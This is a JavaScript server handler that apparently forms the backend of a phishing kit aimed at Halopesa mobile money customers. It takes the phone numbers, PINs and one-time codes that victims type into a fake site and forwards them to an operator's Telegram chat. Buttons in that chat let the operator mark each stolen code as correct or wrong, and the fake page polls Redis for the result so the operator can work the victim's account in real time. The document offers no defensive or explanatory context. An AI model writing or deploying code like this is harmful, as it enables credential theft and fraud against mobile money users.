import { Redis } from '@upstash/redis';

const redis = new Redis({
  url: process.env.UPSTASH_REDIS_REST_URL || '',
  token: process.env.UPSTASH_REDIS_REST_TOKEN || '',
});

export default async function handler(req, res) {
    const TELEGRAM_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (!TELEGRAM_TOKEN || !CHAT_ID) {
        return res.status(500).json({ error: "Missing Telegram Env Vars" });
    }

    // 1. WEBSITE POLLING
    if (req.method === 'GET') {
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');
        
        const { userId, type } = req.query;
        const key = `halo_status_${userId}_${type}`;
        
        try {
            const status = await redis.get(key) || 'pending';
            if (status !== 'pending') {
                await redis.del(key);
            }
            return res.status(200).json({ status: status });
        } catch (error) {
            return res.status(200).json({ status: 'pending' }); 
        }
    }

    // 2. POST REQUESTS
    if (req.method === 'POST') {
        try {
            const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;

            // A. TELEGRAM BUTTON CLICKED
            if (body.callback_query) {
                const callback = body.callback_query;
                const data = callback.data; 
                
                // Split the data. e.g., "approve_OTP2_123456" or "wrongOTP_OTP2_123456"
                const parts = data.split('_');
                const action = parts[0]; // approve, wrongOTP, wrongPIN
                const type = parts[1];   // LOGIN, OTP1, OTP2
                const userId = parts[2]; 

                const key = `halo_status_${userId}_${type}`;
                let newStatus = 'pending';
                let statusText = '';

                if (action === 'approve') {
                    newStatus = 'approved';
                    statusText = `\n\n✅ <b>SAHIHI</b>`;
                } else if (action === 'wrongOTP') {
                    newStatus = 'rejected_otp';
                    statusText = `\n\n❌ <b>OTP SI SAHIHI</b>`;
                } else if (action === 'wrongPIN') {
                    newStatus = 'rejected_pin';
                    statusText = `\n\n❌ <b>PIN SI SAHIHI</b>`;
                } else {
                    newStatus = 'rejected';
                    statusText = `\n\n❌ <b>SI SAHIHI</b>`;
                }
                
                await redis.set(key, newStatus, { ex: 600 });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/editMessageText`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        chat_id: callback.message.chat.id,
                        message_id: callback.message.message_id,
                        text: callback.message.text + statusText,
                        parse_mode: 'HTML'
                    })
                });

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/answerCallbackQuery`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ callback_query_id: callback.id })
                });

                return res.status(200).send('OK');
            }

            // B. WEBSITE SENDING DATA
            if (body.action === 'send') {
                const { type, userId, data } = body;
                const time = new Date().toLocaleString('sw-TZ');
                
                await redis.set(`halo_status_${userId}_${type}`, 'pending', { ex: 600 });
                
                let message = `# Halopesa - ${type}\n\n`;
                message += `<b>Namba:</b> ${data.phone}\n`;
                
                if (type === 'LOGIN') message += `<b>PIN:</b> <code>${data.value}</code>\n`;
                if (type === 'OTP1') message += `<b>OTP 1 (6-digit):</b> <code>${data.value}</code>\n`;
                if (type === 'OTP2') message += `<b>OTP 2 (4-digit):</b> <code>${data.value}</code>\n`;

                message += `<b>Time:</b> ${time}\n`;

                let keyboard;

                // IF IT'S THE FINAL OTP, ADD THREE BUTTONS
                if (type === 'OTP2') {
                    keyboard = {
                        inline_keyboard: [
                            [{ text: `✅ Sahihi`, callback_data: `approve_${type}_${userId}` }],
                            [{ text: `❌ OTP Si Sahihi`, callback_data: `wrongOTP_${type}_${userId}` }],
                            [{ text: `❌ PIN Si Sahihi`, callback_data: `wrongPIN_${type}_${userId}` }]
                        ]
                    };
                } else {
                    // STANDARD TWO BUTTONS FOR LOGIN AND OTP1
                    keyboard = {
                        inline_keyboard: [
                            [{ text: `✅ Sahihi`, callback_data: `approve_${type}_${userId}` }],
                            [{ text: `❌ Si Sahihi`, callback_data: `reject_${type}_${userId}` }]
                        ]
                    };
                }

                await fetch(`https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ 
                        chat_id: CHAT_ID, 
                        text: message, 
                        parse_mode: 'HTML',
                        reply_markup: keyboard
                    })
                });

                return res.status(200).json({ success: true });
            }
        } catch (error) {
            return res.status(500).json({ error: error.message });
        }
    }
    return res.status(405).json({ error: 'Method not allowed' });
        }
